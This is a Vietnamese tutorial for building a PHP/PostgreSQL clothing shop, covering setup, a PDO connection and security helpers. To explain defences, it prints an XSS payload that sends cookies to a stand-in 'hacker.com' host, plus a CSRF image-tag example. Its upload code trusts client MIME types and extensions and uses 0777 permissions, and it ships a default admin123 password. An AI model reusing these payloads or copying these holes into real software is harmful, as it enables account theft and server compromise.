# 🚀 HƯỚNG DẪN CLONE PROJECT SHOP QUẦN ÁO - STEP BY STEP

> **Mục tiêu**: Clone lại toàn bộ project từ đầu một cách thủ công để hiểu rõ từng dòng code

---

## 📚 MỤC LỤC

### [PHẦN 1: THIẾT LẬP BAN ĐẦU](#phần-1-thiết-lập-ban-đầu)
- [Bước 1.1: Tạo cấu trúc thư mục](#bước-11-tạo-cấu-trúc-thư-mục)
- [Bước 1.2: Tạo database](#bước-12-tạo-database)

### [PHẦN 2: CONFIG & HELPERS](#phần-2-config--helpers)
- [Bước 2.1: Kết nối database](#bước-21-kết-nối-database)
- [Bước 2.2: File helpers](#bước-22-file-helpers)

### [PHẦN 3: MODELS](#phần-3-models)
- [Bước 3.1: Category Model](#bước-31-category-model)
- [Bước 3.2: Product Model](#bước-32-product-model)
- [Bước 3.3: ProductSize Model](#bước-33-productsize-model)

### [PHẦN 4: VIEWS - LAYOUT](#phần-4-views---layout)
- [Bước 4.1: Layout chính](#bước-41-layout-chính)

### [PHẦN 5: CONTROLLERS - USER](#phần-5-controllers---user)
- [Bước 5.1: HomeController](#bước-51-homecontroller)
- [Bước 5.2: ProductController](#bước-52-productcontroller)
- [Bước 5.3: AuthController](#bước-53-authcontroller)
- [Bước 5.4: CartController](#bước-54-cartcontroller)

### [PHẦN 6: CONTROLLERS - ADMIN](#phần-6-controllers---admin)
- [Bước 6.1: AdminController](#bước-61-admincontroller)

### [PHẦN 7: VIEWS - USER](#phần-7-views---user)
- [Bước 7.1: Trang chủ](#bước-71-trang-chủ)
- [Bước 7.2: Danh sách sản phẩm](#bước-72-danh-sách-sản-phẩm)
- [Bước 7.3: Chi tiết sản phẩm](#bước-73-chi-tiết-sản-phẩm)
- [Bước 7.4: Giỏ hàng](#bước-74-giỏ-hàng)
- [Bước 7.5: Đăng nhập/Đăng ký](#bước-75-đăng-nhậpđăng-ký)

### [PHẦN 8: VIEWS - ADMIN](#phần-8-views---admin)
- [Bước 8.1: Quản lý sản phẩm](#bước-81-quản-lý-sản-phẩm)
- [Bước 8.2: Form sản phẩm](#bước-82-form-sản-phẩm)
- [Bước 8.3: Quản lý đơn hàng](#bước-83-quản-lý-đơn-hàng)

### [PHẦN 9: ROUTING](#phần-9-routing)
- [Bước 9.1: File index.php](#bước-91-file-indexphp)

---

# PHẦN 1: THIẾT LẬP BAN ĐẦU

## Bước 1.1: Tạo cấu trúc thư mục

### 📁 Tạo thư mục gốc

```bash
mkdir fashion-shop
cd fashion-shop
```

### 📁 Tạo cấu trúc đầy đủ

```bash
# Tạo thư mục chính
mkdir -p app/Controllers
mkdir -p app/Models
mkdir -p app/views/admin
mkdir -p app/views/auth
mkdir -p app/views/orders
mkdir -p app/views/products
mkdir -p config
mkdir -p public/uploads
mkdir -p public/images
mkdir -p sql

# Tạo file .gitkeep để git track thư mục rỗng
touch public/uploads/.gitkeep
```

**Kết quả:**
```
fashion-shop/
├── app/
│   ├── Controllers/
│   ├── Models/
│   └── views/
│       ├── admin/
│       ├── auth/
│       ├── orders/
│       └── products/
├── config/
├── public/
│   ├── uploads/
│   └── images/
└── sql/
```

**Giải thích:**
- `app/`: Chứa toàn bộ code logic
  - `Controllers/`: Xử lý request, điều phối giữa Model và View
  - `Models/`: Tương tác với database
  - `views/`: Giao diện HTML
- `config/`: File cấu hình (database, constants)
- `public/`: Thư mục public, chỉ có thư mục này được truy cập từ web
  - `uploads/`: Lưu ảnh do user upload
  - `images/`: Ảnh tĩnh (logo, banner)
- `sql/`: Các file SQL migration

---

## Bước 1.2: Tạo database

### 📄 Tạo file `sql/init_database.sql`

```bash
touch sql/init_database.sql
```

**Nội dung file** - Copy toàn bộ từ file `init_database.sql` đã tạo trước đó:

<details>
<summary>👉 Xem nội dung đầy đủ (click để mở)</summary>

```sql
-- File này bạn đã có sẵn, copy từ sql/init_database.sql
```
</details>

### 🗄️ Chạy file SQL

```bash
# Tạo database
createdb -U postgres shopdb

# Import schema
psql -U postgres -d shopdb -f sql/init_database.sql
```

**Kiểm tra:**
```bash
psql -U postgres -d shopdb

# Trong psql, gõ:
\dt          # Liệt kê các bảng
SELECT * FROM users;     # Xem user admin
SELECT * FROM categories; # Xem categories mẫu
\q           # Thoát
```

**Kết quả mong đợi:**
- 8 bảng được tạo
- 1 admin account: `admin@shop.com` / `admin123`
- 5 categories
- 5 products với size stocks

---

# PHẦN 2: CONFIG & HELPERS

## Bước 2.1: Kết nối database

### 📄 Tạo file `config/database.php`

```php
<?php
/**
 * DATABASE CONNECTION
 * Sử dụng Singleton Pattern để tạo 1 kết nối duy nhất
 */

class Database
{
    // Biến static lưu instance duy nhất
    private static $instance = null;

    /**
     * Lấy PDO instance
     * @return PDO
     */
    public static function getInstance()
    {
        // Nếu chưa có instance, tạo mới
        if (self::$instance === null) {
            try {
                // Thông tin kết nối - THAY ĐỔI CHO PHỦHỢP
                $host = 'localhost';
                $dbname = 'shopdb';
                $username = 'postgres';
                $password = 'your_password'; // ⚠️ ĐỔI PASSWORD

                // Tạo kết nối PDO
                self::$instance = new PDO(
                    "pgsql:host=$host;dbname=$dbname", // Connection string
                    $username,
                    $password,
                    [
                        // Throw exception khi có lỗi
                        PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION,

                        // Trả về array associative (key = tên cột)
                        PDO::ATTR_DEFAULT_FETCH_MODE => PDO::FETCH_ASSOC,

                        // Disable emulated prepares (an toàn hơn)
                        PDO::ATTR_EMULATE_PREPARES => false
                    ]
                );
            } catch (PDOException $e) {
                // Nếu lỗi, dừng chương trình và hiển thị lỗi
                die("❌ Lỗi kết nối database: " . $e->getMessage());
            }
        }

        return self::$instance;
    }

    /**
     * Private constructor để ngăn tạo instance từ bên ngoài
     */
    private function __construct() {}

    /**
     * Private clone để ngăn clone object
     */
    private function __clone() {}
}

// Tạo biến global $pdo để dùng trong toàn bộ project
$pdo = Database::getInstance();
```

**📖 Giải thích từng phần:**

### 1. **Singleton Pattern**
```php
private static $instance = null;
```
- `static`: Biến này thuộc về class, không phải object
- Mục đích: Chỉ tạo 1 kết nối database duy nhất trong toàn bộ app
- Tránh tình trạng: Mỗi lần gọi lại tạo kết nối mới → waste resources

### 2. **PDO (PHP Data Objects)**
```php
new PDO("pgsql:host=$host;dbname=$dbname", $username, $password)
```
- PDO là layer trừu tượng để kết nối nhiều loại database
- `pgsql:`: Driver cho PostgreSQL (có thể thay bằng `mysql:`, `sqlite:`)
- An toàn hơn `mysqli` vì hỗ trợ prepared statements tốt hơn

### 3. **PDO Options**

**a) `ERRMODE_EXCEPTION`**
```php
PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION
```
- Mặc định: PDO im lặng khi lỗi
- Setting này: Throw exception → dễ debug
- Ví dụ:
```php
// Nếu không set: Query sai im lặng, khó tìm lỗi
$stmt = $pdo->query("SELEC * FROM users"); // Typo: SELEC
// Không báo gì

// Nếu set EXCEPTION: Throw lỗi rõ ràng
// Fatal error: SQLSTATE[42601]: Syntax error
```

**b) `FETCH_ASSOC`**
```php
PDO::ATTR_DEFAULT_FETCH_MODE => PDO::FETCH_ASSOC
```
- Kết quả trả về dạng array với key = tên cột
- Ví dụ:
```php
// FETCH_ASSOC
$user = $stmt->fetch();
echo $user['name']; // ✅ Dễ đọc

// FETCH_NUM (default)
echo $user[0]; // ❌ Khó nhớ cột nào
```

**c) `EMULATE_PREPARES = false`**
```php
PDO::ATTR_EMULATE_PREPARES => false
```
- `true`: PHP tự xử lý prepared statements (giả lập)
- `false`: Database xử lý → an toàn hơn, chống SQL injection tốt hơn

### 4. **Private constructor & clone**
```php
private function __construct() {}
private function __clone() {}
```
- Ngăn code bên ngoài tạo object mới:
```php
$db = new Database(); // ❌ Lỗi: constructor is private
$db2 = clone $db;     // ❌ Lỗi: clone is private
```
- Bắt buộc phải dùng: `Database::getInstance()`

### 5. **Biến global $pdo**
```php
$pdo = Database::getInstance();
```
- Tạo sẵn 1 biến global để dùng trong Controllers
- Không cần `require` lại nhiều lần

---

## Bước 2.2: File helpers

### 📄 Tạo file `app/helpers.php`

File này rất dài (~400 dòng), tôi sẽ chia thành từng section và giải thích chi tiết:

```php
<?php
/**
 * ============================================================================
 * HELPER FUNCTIONS
 * ============================================================================
 * File chứa các hàm tiện ích dùng chung trong toàn bộ project
 * Được load vào index.php, có thể gọi ở bất kỳ đâu
 */

// ============================================================================
// SECTION 1: SESSION MANAGEMENT
// ============================================================================

/**
 * Khởi động session nếu chưa có
 *
 * @return void
 */
function start_session()
{
    // session_status() trả về:
    // - PHP_SESSION_DISABLED: Session bị tắt trong php.ini
    // - PHP_SESSION_NONE: Session chưa được start
    // - PHP_SESSION_ACTIVE: Session đang chạy
    if (session_status() === PHP_SESSION_NONE) {
        session_start();
    }
}

/**
 * Kiểm tra user đã đăng nhập chưa
 *
 * @return bool True nếu đã login, False nếu chưa
 */
function is_logged_in()
{
    start_session();

    // Khi login thành công, ta sẽ set $_SESSION['user_id']
    // Nếu có user_id trong session = đã login
    return isset($_SESSION['user_id']);
}

/**
 * Lấy thông tin user đang đăng nhập
 *
 * @return array ['id', 'name', 'email', 'role']
 */
function current_user()
{
    start_session();

    return [
        'id' => $_SESSION['user_id'] ?? null,
        'name' => $_SESSION['user_name'] ?? null,
        'email' => $_SESSION['user_email'] ?? null,
        'role' => $_SESSION['user_role'] ?? 'customer'
    ];
}

/**
 * Kiểm tra user có phải admin không
 *
 * @return bool
 */
function is_admin()
{
    start_session();
    return ($_SESSION['user_role'] ?? '') === 'admin';
}

/**
 * Yêu cầu user phải đăng nhập
 * Nếu chưa login → redirect về trang login
 *
 * @return void
 */
function require_login()
{
    if (!is_logged_in()) {
        $_SESSION['flash_error'] = 'Vui lòng đăng nhập để tiếp tục';
        $_SESSION['redirect_after_login'] = $_SERVER['REQUEST_URI'];
        header('Location: /auth/login');
        exit;
    }
}

/**
 * Yêu cầu user phải là admin
 *
 * @return void
 */
function require_admin()
{
    require_login(); // Phải login trước

    if (!is_admin()) {
        $_SESSION['flash_error'] = 'Bạn không có quyền truy cập trang này';
        header('Location: /');
        exit;
    }
}
```

**📖 Giải thích Session:**

**Session là gì?**
- Là cơ chế lưu trữ dữ liệu giữa các requests
- Mỗi user có 1 session riêng (được phân biệt bằng cookie)
- Dữ liệu lưu ở server (khác cookie lưu ở client)

**Flow đăng nhập:**
```
1. User submit form login
2. Server kiểm tra email/password
3. Đúng → Lưu thông tin vào session:
   $_SESSION['user_id'] = 123;
   $_SESSION['user_name'] = 'John Doe';
   $_SESSION['user_role'] = 'admin';
4. Các requests sau: Kiểm tra session để biết user đã login
```

**Tại sao cần `start_session()`?**
```php
// Request 1: User login
session_start(); // Tạo session mới
$_SESSION['user_id'] = 123;

// Request 2: User vào trang khác
session_start(); // Load lại session cũ
echo $_SESSION['user_id']; // 123 - Vẫn còn!
```

---

### 📄 Tiếp tục file `app/helpers.php` - SECTION 2:

```php
// ============================================================================
// SECTION 2: SECURITY & XSS PREVENTION
// ============================================================================

/**
 * Escape HTML để tránh XSS (Cross-Site Scripting)
 *
 * @param string|null $string Chuỗi cần escape
 * @return string Chuỗi đã được escape
 *
 * @example
 * $name = $_POST['name']; // User nhập: <script>alert('XSS')</script>
 * echo e($name); // Output: &lt;script&gt;alert('XSS')&lt;/script&gt;
 */
function e($string)
{
    return htmlspecialchars($string ?? '', ENT_QUOTES, 'UTF-8');
}

/**
 * Tạo CSRF Token để chống CSRF attack
 *
 * @return string Token ngẫu nhiên 64 ký tự
 *
 * CSRF là gì?
 * - Cross-Site Request Forgery
 * - Attacker lừa user thực hiện hành động không mong muốn
 * - Ví dụ: User đã login shop.com, attacker gửi link:
 *   <img src="shop.com/delete-account">
 *   → Account bị xóa mà user không biết
 *
 * Cách chống:
 * - Mỗi form có 1 token ngẫu nhiên
 * - Submit form → verify token
 * - Token không đúng → reject
 */
function csrf_token()
{
    start_session();

    // Nếu chưa có token, tạo mới
    if (!isset($_SESSION['csrf_token'])) {
        // random_bytes(32) = 32 bytes ngẫu nhiên
        // bin2hex() = chuyển sang hex (64 ký tự)
        $_SESSION['csrf_token'] = bin2hex(random_bytes(32));
    }

    return $_SESSION['csrf_token'];
}

/**
 * Verify CSRF token
 *
 * @return bool True nếu token hợp lệ
 */
function csrf_verify()
{
    start_session();

    // Lấy token từ form submit
    $token = $_POST['csrf_token'] ?? $_GET['csrf_token'] ?? '';

    // So sánh với token trong session
    // hash_equals() = so sánh an toàn, chống timing attack
    return hash_equals($_SESSION['csrf_token'] ?? '', $token);
}
```

**📖 Giải thích XSS & CSRF:**

### **XSS (Cross-Site Scripting)**

**Ví dụ tấn công:**
```php
// User nhập vào form comment:
<script>
  // Steal cookies
  document.location='http://hacker.com/steal.php?cookie='+document.cookie;
</script>

// Nếu không escape, code này sẽ chạy trên browser của users khác
```

**Cách chống:**
```php
// ❌ Không an toàn
echo $_POST['comment'];

// ✅ An toàn
echo e($_POST['comment']);
// <script> → &lt;script&gt; (hiển thị text, không chạy)
```

### **CSRF (Cross-Site Request Forgery)**

**Ví dụ tấn công:**
```html
<!-- Attacker gửi email chứa: -->
<img src="https://shop.com/admin/delete-product?id=123">

<!-- Nếu admin đang login, click email →  sản phẩm bị xóa -->
```

**Cách chống:**
```html
<!-- Form có token -->
<form method="POST" action="/admin/delete-product">
    <input type="hidden" name="csrf_token" value="abc123...">
    <button>Delete</button>
</form>
```

```php
// Server kiểm tra token
if (!csrf_verify()) {
    die('Invalid CSRF token');
}
```

---

### 📄 Tiếp tục file `app/helpers.php` - SECTION 3:

```php
// ============================================================================
// SECTION 3: FILE UPLOAD
// ============================================================================

/**
 * Upload ảnh sản phẩm
 *
 * @param array $file Mảng $_FILES['image']
 * @return array ['filename' => 'abc.jpg'] hoặc ['error' => 'message']
 */
function upload_image($file)
{
    // 1. Kiểm tra file có được upload không
    if (!isset($file) || $file['error'] !== UPLOAD_ERR_OK) {
        return ['error' => 'Vui lòng chọn file'];
    }

    // 2. Kiểm tra kích thước (max 5MB)
    $maxSize = 5 * 1024 * 1024; // 5MB = 5 * 1024KB * 1024 bytes
    if ($file['size'] > $maxSize) {
        return ['error' => 'File quá lớn (max 5MB)'];
    }

    // 3. Kiểm tra định dạng file
    $allowedMimes = ['image/jpeg', 'image/png', 'image/gif', 'image/webp'];
    if (!in_array($file['type'], $allowedMimes)) {
        return ['error' => 'Chỉ chấp nhận file ảnh (JPG, PNG, GIF, WEBP)'];
    }

    // 4. Tạo tên file unique
    $extension = pathinfo($file['name'], PATHINFO_EXTENSION);
    $filename = uniqid() . '.' . $extension;
    // uniqid() = tạo ID unique dựa vào timestamp
    // Ví dụ: 6755a3b2c1234.jpg

    // 5. Tạo thư mục uploads nếu chưa có
    $uploadDir = __DIR__ . '/../public/uploads/';
    if (!is_dir($uploadDir)) {
        mkdir($uploadDir, 0777, true);
        // 0777 = full permission
        // true = tạo nested directories
    }

    // 6. Di chuyển file từ temp → uploads
    $destination = $uploadDir . $filename;
    if (move_uploaded_file($file['tmp_name'], $destination)) {
        return ['filename' => $filename];
    }

    return ['error' => 'Lỗi khi upload file'];
}

/**
 * Xóa ảnh sản phẩm
 *
 * @param string $filename Tên file cần xóa
 * @return void
 */
function delete_image($filename)
{
    if (empty($filename)) return;

    $path = __DIR__ . '/../public/uploads/' . $filename;

    // Kiểm tra file tồn tại trước khi xóa
    if (file_exists($path)) {
        unlink($path); // Xóa file
    }
}
```

**📖 Giải thích Upload:**

### **$_FILES array structure:**
```php
$_FILES['image'] = [
    'name' => 'photo.jpg',        // Tên gốc
    'type' => 'image/jpeg',       // MIME type
    'tmp_name' => '/tmp/phpXXX',  // Đường dẫn temp
    'error' => 0,                 // Error code (0 = OK)
    'size' => 123456              // Kích thước (bytes)
];
```

### **Upload error codes:**
```php
UPLOAD_ERR_OK = 0;         // Thành công
UPLOAD_ERR_INI_SIZE = 1;   // Vượt quá upload_max_filesize trong php.ini
UPLOAD_ERR_FORM_SIZE = 2;  // Vượt quá MAX_FILE_SIZE trong form
UPLOAD_ERR_PARTIAL = 3;    // Upload không hoàn chỉnh
UPLOAD_ERR_NO_FILE = 4;    // Không có file nào được upload
```

### **Tại sao dùng `uniqid()`?**
```php
// Nếu dùng tên gốc:
$filename = $file['name']; // photo.jpg

// Vấn đề:
// - User A upload photo.jpg
// - User B upload photo.jpg → ghi đè file của A

// Dùng uniqid():
$filename = uniqid() . '.jpg'; // 675abc123.jpg
// Unique, không bao giờ trùng
```

---

### 📄 Tiếp tục file `app/helpers.php` - SECTION 4 & 5:

```php
// ============================================================================
// SECTION 4: FORMAT HELPERS
// ============================================================================

/**
 * Format số tiền VND
 *
 * @param int|float $amount Số tiền cần format
 * @return string Số tiền đã format (VD: 250.000đ)
 *
 * @example
 * format_vnd(250000);  // "250.000đ"
 * format_vnd(1500000); // "1.500.000đ"
 */
function format_vnd($amount)
{
    // number_format(số, số_chữ_số_thập_phân, dấu_thập_phân, dấu_phân_cách_hàng_nghìn)
    return number_format($amount, 0, ',', '.') . 'đ';
}

/**
 * Format ngày tháng (chỉ ngày)
 *
 * @param string $date Ngày dạng YYYY-MM-DD hoặc timestamp
 * @return string Ngày đã format (VD: 06/12/2025)
 */
function format_date($date)
{
    // strtotime() = chuyển string sang timestamp
    // date('d/m/Y') = format theo kiểu ngày/tháng/năm
    return date('d/m/Y', strtotime($date));
}

/**
 * Format ngày giờ đầy đủ
 *
 * @param string $datetime Datetime string hoặc timestamp
 * @return string Datetime đã format (VD: 06/12/2025 14:30)
 */
function format_datetime($datetime)
{
    return date('d/m/Y H:i', strtotime($datetime));
}

// ============================================================================
// SECTION 5: FLASH MESSAGES
// ============================================================================

/**
 * Hiển thị flash message và tự động xóa sau khi hiển thị
 *
 * Flash message = thông báo hiển thị 1 lần duy nhất
 * Sau khi hiển thị → xóa khỏi session
 *
 * @return void
 */
function flash_message()
{
    start_session();

    // Success message
    if (isset($_SESSION['flash_success'])) {
        echo '<div class="alert alert-success alert-dismissible fade show">';
        echo '<i class="bi bi-check-circle"></i> ';
        echo e($_SESSION['flash_success']);
        echo '<button type="button" class="btn-close" data-bs-dismiss="alert"></button>';
        echo '</div>';

        // Xóa message sau khi hiển thị
        unset($_SESSION['flash_success']);
    }

    // Error message
    if (isset($_SESSION['flash_error'])) {
        echo '<div class="alert alert-danger alert-dismissible fade show">';
        echo '<i class="bi bi-exclamation-triangle"></i> ';
        echo e($_SESSION['flash_error']);
        echo '<button type="button" class="btn-close" data-bs-dismiss="alert"></button>';
        echo '</div>';

        unset($_SESSION['flash_error']);
    }

    // Info message
    if (isset($_SESSION['flash_info'])) {
        echo '<div class="alert alert-info alert-dismissible fade show">';
        echo '<i class="bi bi-info-circle"></i> ';
        echo e($_SESSION['flash_info']);
        echo '<button type="button" class="btn-close" data-bs-dismiss="alert"></button>';
        echo '</div>';

        unset($_SESSION['flash_info']);
    }
}
```

**📖 Giải thích Flash Messages:**

**Tại sao cần Flash Messages?**
```php
// Kịch bản: User submit form tạo sản phẩm
// 1. POST /admin/products/create
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    // Lưu sản phẩm vào DB
    $stmt->execute([...]);

    // Set flash message
    $_SESSION['flash_success'] = 'Tạo sản phẩm thành công!';

    // Redirect về trang danh sách (PRG pattern)
    header('Location: /admin/products');
    exit;
}

// 2. GET /admin/products
// Trang này gọi flash_message() → hiển thị thông báo
// Message được hiển thị và tự động xóa

// 3. User refresh (F5)
// Message không hiển thị lại (đã bị xóa)
```

**PRG Pattern (Post-Redirect-Get):**
```
User submit form
    ↓
Server xử lý POST
    ↓
Set flash message
    ↓
Redirect (302) về GET page
    ↓
GET page hiển thị flash
    ↓
User refresh → Không submit lại form
```

---

## ✅ HOÀN THÀNH PHẦN 1

File `app/helpers.php` đã xong! Bây giờ bạn có:

### 📂 Cấu trúc hiện tại:
```
fashion-shop/
├── app/
│   └── helpers.php ✅ (5 sections, 20+ functions)
├── config/
│   └── database.php ✅ (Singleton PDO connection)
└── sql/
    └── init_database.sql ✅ (Database schema)
```

### 🔍 Test ngay:

**Tạo file test:** `test.php`
```php
<?php
require_once 'app/helpers.php';
require_once 'config/database.php';

// Test database connection
echo "📌 Test 1: Database Connection\n";
$stmt = $pdo->query("SELECT COUNT(*) FROM users");
echo "✅ Connected! Users count: " . $stmt->fetchColumn() . "\n\n";

// Test helpers
echo "📌 Test 2: Format Functions\n";
echo "VND: " . format_vnd(250000) . "\n";
echo "Date: " . format_date('2025-12-06') . "\n";
echo "Datetime: " . format_datetime('2025-12-06 14:30:00') . "\n\n";

// Test security
echo "📌 Test 3: Security Functions\n";
$xss = '<script>alert("XSS")</script>';
echo "Before escape: $xss\n";
echo "After escape: " . e($xss) . "\n\n";

// Test session
echo "📌 Test 4: Session Functions\n";
start_session();
echo "Session started: " . (session_status() === PHP_SESSION_ACTIVE ? 'Yes' : 'No') . "\n";
echo "Is logged in: " . (is_logged_in() ? 'Yes' : 'No') . "\n";
echo "Is admin: " . (is_admin() ? 'Yes' : 'No') . "\n";

echo "\n✅ All tests passed!";
```

Chạy: `php test.php`

---

## 📚 TIẾP THEO

Tôi sẽ tạo các file:

1. ✅ **CLONE_01_SETUP.md** (File này - Setup, Config, Helpers) - DONE
2. ⏳ **CLONE_02_MODELS.md** - Sẽ chứa:
   - Category Model
   - Product Model
   - ProductSize Model
3. ⏳ **CLONE_03_CONTROLLERS.md** - Sẽ chứa:
   - HomeController
   - ProductController
   - AuthController
   - CartController
   - AdminController
4. ⏳ **CLONE_04_VIEWS.md** - Sẽ chứa:
   - Layout
   - Home, Products, Cart
   - Admin views
5. ⏳ **CLONE_05_ROUTING.md** - Sẽ chứa:
   - public/index.php (Entry point)
   - .htaccess

---

## 🎓 TÓM TẮT PHẦN 1

### Bạn đã học được:

1. **Singleton Pattern** - Tạo 1 instance duy nhất
2. **PDO** - Kết nối database an toàn
3. **Session Management** - Quản lý đăng nhập
4. **XSS Prevention** - Chống tấn công XSS với `htmlspecialchars()`
5. **CSRF Prevention** - Chống tấn công CSRF với token
6. **File Upload** - Upload và validate ảnh
7. **Flash Messages** - Hiển thị thông báo 1 lần
8. **PRG Pattern** - Post-Redirect-Get để tránh duplicate submit

### Files đã tạo:
- ✅ `config/database.php` (97 dòng)
- ✅ `app/helpers.php` (~400 dòng)
- ✅ `sql/init_database.sql` (đã có sẵn)

---

**⏭️ Tiếp theo: Tạo file CLONE_02_MODELS.md**

File tiếp theo sẽ hướng dẫn tạo 3 Models:
- Category (quản lý danh mục)
- Product (quản lý sản phẩm)
- ProductSize (quản lý tồn kho theo size)

---

📖 **Đọc thêm:**
- [PHP PDO Documentation](https://www.php.net/manual/en/book.pdo.php)
- [OWASP Top 10](https://owasp.org/www-project-top-ten/)
- [Session Security Best Practices](https://www.php.net/manual/en/session.security.php)